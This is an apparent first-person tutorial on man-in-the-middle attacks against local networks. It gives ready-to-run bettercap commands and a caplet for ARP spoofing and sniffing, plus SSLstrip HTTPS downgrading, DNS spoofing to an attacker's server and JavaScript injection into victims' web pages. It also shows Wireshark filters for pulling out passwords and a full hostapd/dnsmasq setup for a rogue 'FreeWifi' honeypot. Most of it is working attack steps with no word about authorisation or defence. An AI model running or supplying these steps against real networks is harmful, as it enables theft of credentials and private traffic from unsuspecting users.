# Network Hacking - Post Connection Attacks - MITM Attacks

## What is ARP Poisoning?

ARP (Address Resolution Protocol) maps IP addresses to MAC addresses on a local network. When a device wants to talk to 192.168.1.1 (the router), it broadcasts "who has 192.168.1.1?" and the router replies with its MAC address.

ARP has no authentication. Any device can send a reply claiming to be any IP. This is ARP spoofing.

In an ARP poisoning attack, I send fake ARP replies to:
- The **victim** — "the router's IP (192.168.1.1) is at MY MAC"
- The **router** — "the victim's IP is at MY MAC"

Both devices update their ARP tables with my MAC. Now all traffic between them flows through my machine. I'm in the middle — a Man-in-the-Middle.

```
Normal:    Victim ←→ Router
MITM:      Victim ←→ Me ←→ Router
```

I can read everything, modify it, or drop it.

---

## Intercepting Network Traffic

Before running the attack, I need to enable IP forwarding. Without it, my machine drops the packets instead of forwarding them, which just kills the victim's connection.

```bash
# Enable IP forwarding (temporary — resets on reboot)
echo 1 > /proc/sys/net/ipv4/ip_forward

# Or permanently:
sudo nano /etc/sysctl.conf
# Set: net.ipv4.ip_forward = 1
sudo sysctl -p
```

---

## Bettercap Basics

Bettercap is the main MITM tool — it replaces the older `arpspoof`. It's more capable and has a web UI.

```bash
# Install
sudo apt install bettercap

# Start bettercap on an interface
sudo bettercap -iface wlan0

# Or on eth0 (wired)
sudo bettercap -iface eth0
```

Once inside the bettercap interactive shell:

```
# Show help
help

# List all modules
help net.probe

# Show nearby hosts
net.probe on
net.show
```

---

## ARP Spoofing Using Bettercap

```bash
sudo bettercap -iface wlan0
```

Inside bettercap:

```
# Start the ARP spoofer (targets all devices by default)
set arp.spoof.fullduplex true
set arp.spoof.targets 192.168.1.10    # specific target IP
arp.spoof on

# Start sniffing
net.sniff on
```

`fullduplex true` means I poison both the victim and the router — bidirectional MITM. Without it, I only see traffic in one direction.

---

## Spying on Network Devices (Capturing Passwords, Visited Websites...etc)

With the MITM in place and `net.sniff on`, bettercap captures all plaintext traffic.

HTTP credentials, form submissions, and visited URLs show up in the bettercap output automatically.

```bash
# More verbose sniffing — show all HTTP requests
set net.sniff.verbose true
net.sniff on
```

For HTTP sites, I can see:
- Full URLs visited
- POST data (login forms, search queries)
- Cookies

> HTTPS encrypts this. Plaintext credentials only appear on HTTP (unencrypted) sites.

---

## Creating a Custom Spoofing Script

Bettercap supports caplets — script files that automate sequences of commands.

```bash
# Create a caplet file
nano mitm.cap
```

```
# mitm.cap
set arp.spoof.fullduplex true
set arp.spoof.targets 192.168.1.10
arp.spoof on
set net.sniff.verbose false
net.sniff on
```

```bash
# Run the caplet
sudo bettercap -iface wlan0 -caplet mitm.cap
```

This makes it easy to repeat the same attack setup without typing commands manually.

---

## Bypassing HTTPS

Most sites now use HTTPS, which encrypts traffic end-to-end. Even as a MITM, I can't read the content of HTTPS traffic — only the destination hostname (via SNI in the TLS handshake).

### HTTPS downgrade with SSLstrip

SSLstrip intercepts HTTPS redirects and rewrites them to HTTP, so the victim communicates with me over HTTP while I communicate with the server over HTTPS.

```bash
# In bettercap
set https.proxy.sslstrip true
https.proxy on
arp.spoof on
net.sniff on
```

> HSTS (HTTP Strict Transport Security) defeats SSLstrip. Modern browsers enforce HSTS for major sites, so this only works on sites without HSTS or on first-time connections.

### What I can still see over HTTPS

- The domain the victim is visiting (SNI in TLS handshake)
- DNS queries (unless DNS-over-HTTPS is enabled)
- Timing and size of requests (traffic analysis)

---

## DNS Spoofing - Controlling DNS Requests on the Network

DNS translates domain names to IP addresses. With MITM in place, I can intercept DNS queries and return fake responses — redirecting the victim to a server I control.

```bash
# In bettercap
set dns.spoof.domains example.com, *.example.com
set dns.spoof.address 192.168.1.100   # IP of my fake server
dns.spoof on
```

When the victim visits `example.com`, their DNS query hits me first. I respond with `192.168.1.100` instead of the real IP. Their browser loads my page.

Combined with a cloned login page, this is a phishing attack at the network level.

---

## Injecting Javascript Code

With HTTP traffic flowing through me, I can inject arbitrary JavaScript into web pages the victim views.

```bash
# In bettercap
set http.proxy.script /path/to/inject.js
http.proxy on
```

Sample inject script (`inject.js`):

```javascript
// This runs on every HTTP page the victim loads
function onResponse(req, res) {
    if (res.ContentType.indexOf('text/html') == 0) {
        var body = res.ReadBody();
        res.Body = body.replace(
            '</body>',
            '<script>alert("You have been pwned")</script></body>'
        );
    }
}
```

This kind of injection can steal session cookies, redirect to malicious sites, or silently log keystrokes.

---

## Doing All of The Above Using a Graphical Interface

Bettercap has a web UI that wraps all these features in a browser-based interface.

```bash
# Start bettercap with the web UI
sudo bettercap -iface wlan0 -caplet http-ui

# Default URL
# http://127.0.0.1:8081
# Default credentials: user / pass
```

The web UI shows live hosts, lets me toggle modules, and displays captured data — all without the command-line shell.

---

## Wireshark - Basic Overview & How to Use It With MITM Attacks

Wireshark is a packet analyzer. With MITM active and traffic flowing through my machine, Wireshark lets me inspect every packet in detail.

```bash
sudo wireshark
```

Select the interface → click the shark fin to start capturing.

### Interface

- **Packet list** (top) — one row per packet, colored by protocol
- **Packet details** (middle) — expandable tree of all headers/fields
- **Packet bytes** (bottom) — raw hex

Color coding: green = TCP, blue = DNS/UDP, black = errors.

---

## Wireshark - Sniffing & Analysing Data

With the MITM running, I open Wireshark on the same interface. Every packet flowing through gets captured.

Key protocols to look for:
- `HTTP` — plaintext web traffic
- `DNS` — domain lookups
- `FTP` — plaintext file transfers
- `TELNET` — plaintext remote access
- `SMTP/POP3` — email (often plaintext)

---

## Wireshark - Using Filters, Tracing & Dissecting Packets

Wireshark's display filter language is powerful. These are the ones I use most:

```
# Filter by protocol
http
dns
ftp
tcp
udp

# Filter by IP
ip.addr == 192.168.1.10
ip.src == 192.168.1.10
ip.dst == 192.168.1.1

# Filter by port
tcp.port == 80
tcp.port == 443

# HTTP GET requests only
http.request.method == "GET"

# HTTP POST requests (usually contain submitted data)
http.request.method == "POST"

# Combine filters
http && ip.addr == 192.168.1.10
```

### Following a TCP stream

Right-click any packet → Follow → TCP Stream. This reassembles the full conversation and shows it as readable text — great for seeing HTTP requests and responses in full.

---

## Wireshark - Capturing Passwords & Anything Sent By Any Device In The Network

### HTTP credentials

Filter: `http.request.method == "POST"` then look in the packet details for the HTTP form data. Login credentials submitted over HTTP are visible in plaintext.

### FTP credentials

FTP sends credentials unencrypted:

```
Filter: ftp
```

Look for `USER` and `PASS` commands in the packet list.

### Using Wireshark's built-in credential extraction

Edit → Preferences → Protocols → HTTP → set any relevant ports.

Or use the built-in credentials extractor:
Tools → Credentials — Wireshark automatically extracts credentials from supported protocols.

---

## Creating a Fake Access Point (Honeypot) - Theory

A fake access point (honeypot AP) is a rogue wireless network designed to lure victims into connecting. Once connected, all their traffic flows through the attacker's machine.

The setup:
1. My machine runs a fake AP (same SSID as a popular public network — "Starbucks", "Airport Free WiFi", etc.)
2. Provide DHCP so clients get an IP address
3. Route their traffic through my machine (and optionally out through a real internet connection)
4. Run MITM tools to capture or modify their traffic

This works because devices automatically connect to saved networks by SSID. If they've connected to "Airport Free WiFi" before, they'll connect to mine automatically.

---

## Creating a Fake Access Point (Honeypot) - Practical

### Using hostapd + dnsmasq

```bash
sudo apt install hostapd dnsmasq

# hostapd config
nano /etc/hostapd/hostapd.conf
```

```
interface=wlan0
driver=nl80211
ssid=FreeWifi
hw_mode=g
channel=6
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
```

```bash
# dnsmasq config (DHCP + DNS)
nano /etc/dnsmasq.conf
```

```
interface=wlan0
dhcp-range=10.0.0.10,10.0.0.100,12h
dhcp-option=3,10.0.0.1
dhcp-option=6,10.0.0.1
server=8.8.8.8
```

```bash
# Set IP on the AP interface
sudo ifconfig wlan0 10.0.0.1 netmask 255.255.255.0

# Start services
sudo hostapd /etc/hostapd/hostapd.conf &
sudo dnsmasq

# Enable IP forwarding and NAT to share internet (optional)
echo 1 > /proc/sys/net/ipv4/ip_forward
sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
```

Now devices connecting to "FreeWifi" get an IP and go through my machine. I can run bettercap or Wireshark on `wlan0` to capture everything.

---


_@kayShahbaaz (kayn0x)_
